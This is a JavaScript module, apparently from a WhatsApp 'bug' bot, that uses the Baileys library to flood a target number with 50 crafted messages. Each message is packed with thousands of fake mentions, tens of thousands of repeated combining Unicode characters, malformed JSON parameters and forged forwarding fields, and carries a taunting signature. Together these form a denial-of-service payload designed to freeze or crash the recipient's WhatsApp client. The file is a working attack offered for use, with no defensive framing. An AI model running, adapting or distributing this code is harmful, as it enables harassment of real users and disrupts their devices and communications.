// bugs/blank.js
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function blankMessage(arc, target) {
  const floodXMention = [
    "0@s.whatsapp.net",
    "13135550002@s.whatsapp.net",
    ...Array.from({ length: 5000 }, () =>
      "1" + Math.floor(Math.random() * 999999) + "@s.whatsapp.net"
    ),
  ];

  for (let i = 0; i < 50; i++) {
    const mediaFlood = {
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: { text: "FROMZERO BACK BICH😈😈" },
            contextInfo: {
              forwardingScore: 9999,
              isForwarded: true,
              participant: "0@s.whatsapp.net",
              remoteJid: "status@broadcast",
              mentionedJid: floodXMention,
              ephemeralSettingTimestamp: 9741,
              entryPointConversionSource: "WhatsApp.com",
              entryPointConversionApp: "WhatsApp",
              disappearingMode: {
                initiator: "INITIATED_BY_OTHER",
                trigger: "ACCOUNT_SETTING",
              },
            },
            nativeFlowMessage: {
              buttons: [
                { name: "single_select", buttonParamsJson: "" },
                { name: "call_permission_request", buttonParamsJson: JSON.stringify({ status: true }) },
              ],
              messageParamsJson: "{{".repeat(10000),
            },
          },
          extendedTextMessage: {
            text:
              "¤๋ࣧࣧࣧࣧࣧ͜͡𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭𑲭ࣩࣩࣩࣩࣩࣩࣩࣧࣧࣧꦾ".repeat(20000) +
              "@1".repeat(20000),
            contextInfo: {
              stanzaId: target,
              participant: target,
              quotedMessage: {
                conversation:
                  "FROMEZERO HERE😈😈" + "ꦾ࣯࣯".repeat(50000) + "@1".repeat(20000),
              },
              disappearingMode: {
                initiator: "CHANGED_IN_CHAT",
                trigger: "CHAT_SETTING",
              },
            },
            inviteLinkGroupTypeV2: "DEFAULT",
          },
        },
      },
    };

    try {
      const msg = generateWAMessageFromContent(target, mediaFlood, {});
      await arc.relayMessage(target, msg.message, {
        messageId: msg.key.id,
        statusJidList: [target],
      });
    } catch (err) {
      console.error("Blank Error:", err.message);
    }
  }
}

module.exports = { blankMessage };